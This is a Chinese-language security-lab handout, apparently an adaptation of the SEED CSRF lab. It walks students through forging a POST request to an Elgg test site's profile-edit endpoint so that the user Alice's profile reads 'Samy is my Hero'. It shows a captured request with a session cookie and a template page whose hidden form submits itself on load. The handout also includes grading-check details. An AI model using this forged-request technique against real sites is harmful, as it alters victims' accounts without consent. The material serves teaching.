接下来，Samy 想让 Alice 的资料写上“Samy is my Hero”，让所有人都看到。Alice 绝不会这样写，所以你来伪造写这句话的请求。Samy 可以在 Elgg 里给 Alice 发一条消息，附上指向他网站 `www.attacker32.com` 的链接；她一打开，他的网页就发动攻击。

用户要修改自己的资料，就在 Elgg 的资料页面上填好表单并提交。这会向服务器端脚本 `/profile/edit.php` 发送 POST 请求，由它做出修改。`edit.php` 也接受 GET 请求，所以任务 2 的办法也行得通。但在这个任务里，你必须在 Alice 访问你的网页时，从她的浏览器伪造 POST 请求。

1. 看看请求里有什么：打开网络工具（任务 1），以 Samy 身份编辑你自己的资料，查看请求。GET 请求把参数放在 URL 里，POST 请求则把参数放在消息体里。你可能会看到类似下面的内容，参数在两个 ✰ 符号之间：

   ```
   http://www.seed-server.com/action/profile/edit

   POST /action/profile/edit HTTP/1.1
   Host: www.seed-server.com
   User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux i686; rv:23.0) ...
   Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
   Accept-Language: en-US,en;q=0.5
   Accept-Encoding: gzip, deflate
   Referer: http://www.seed-server.com/profile/elgguser1/edit
   Cookie: Elgg=p0dci8baqrl4i2ipv2mio3po05
   Connection: keep-alive
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 642
   __elgg_token=fc98784a9fbd02b68682bbb0e75b428b&__elgg_ts=1403464813  ✰
   &name=elgguser1&description=%3Cp%3Iamelgguser1%3C%2Fp%3E
   &accesslevel%5Bdescription%5D=2&briefdescription= Iamelgguser1
   &accesslevel%5Bbriefdescription%5D=2&location=US
   ......                                                              ✰
   ```

2. 用下面 SEED 的示例代码做你的网页，它就是 `~/lab/attacker` 里的 `editprofile.html`；攻击者网站以 `http://www.attacker32.com/editprofile.html` 提供它。示例原样是不能用的：修改它来完成攻击。

   ```html
   <html>
   <body>
   <h1>This page forges an HTTP POST request.</h1>
   <script type="text/javascript">

   function forge_post()
   {
       var fields;

       // The following are form entries need to be filled out by attackers.
       // The entries are made hidden, so the victim won't be able to see them.
       fields += "<input type='hidden' name='name' value='****'>";
       fields += "<input type='hidden' name='briefdescription' value='****'>";
       fields += "<input type='hidden' name='accesslevel[briefdescription]'
                                       value='2'>";                         // ①
       fields += "<input type='hidden' name='guid' value='****'>";

       // Create a <form> element.
       var p = document.createElement("form");

       // Construct the form
       p.action = "http://www.example.com";
       p.innerHTML = fields;
       p.method = "post";

       // Append the form to the current page.
       document.body.appendChild(p);

       // Submit the form
       p.submit();
   }


   // Invoke forge_post() after the page is loaded.
   window.onload = function() { forge_post();}
   </script>
   </body>
   </html>
   ```

   在第 ① 行，值 `2` 把字段的访问级别设为公开。没有它，访问级别默认是私有的，别人看不到这个字段。

3. 以 Alice 的身份试一试：以 `alice` 登录 Elgg，然后打开你的网页。

> **Note:** 在 `~/lab/attacker/editprofile.html` 里，示例代码的第 ① 行写在同一行上。

> **Questions:**
>
> - **问题 1：** 伪造的请求需要 Alice 的用户 ID（guid）。Boby 专门针对 Alice，需要在攻击前拿到她的 guid。他不知道她的 Elgg 密码，没法以她的身份登录去查。他怎样才能拿到？
> - **问题 2：** Boby 想攻击访问他网页的任何人，事先并不知道他们是谁。他还能用 CSRF 修改访问者的 Elgg 资料吗？解释原因。

> **Differs from SEED:** SEED 的讲义用“HTTP Header Live”插件查看请求；这里改用 Firefox 的网络工具。

> **Check:** 检查先清空 Alice 的资料（每个字段都清空，显示名改回 Alice），再在她的简介里放一段编造的文字。然后它在你的 Firefox 里开一个隐藏标签页，以 Alice 身份登录，打开 `http://www.attacker32.com/editprofile.html`。之后如果她的简介写着“Samy is my Hero”（大小写不限），所有人都能看到，并且是这次访问改的，就通过。检查运行时不要使用 Elgg：如果在此期间有任何人用了它，检查就无法判断自己的访问做了什么，结果是不通过。
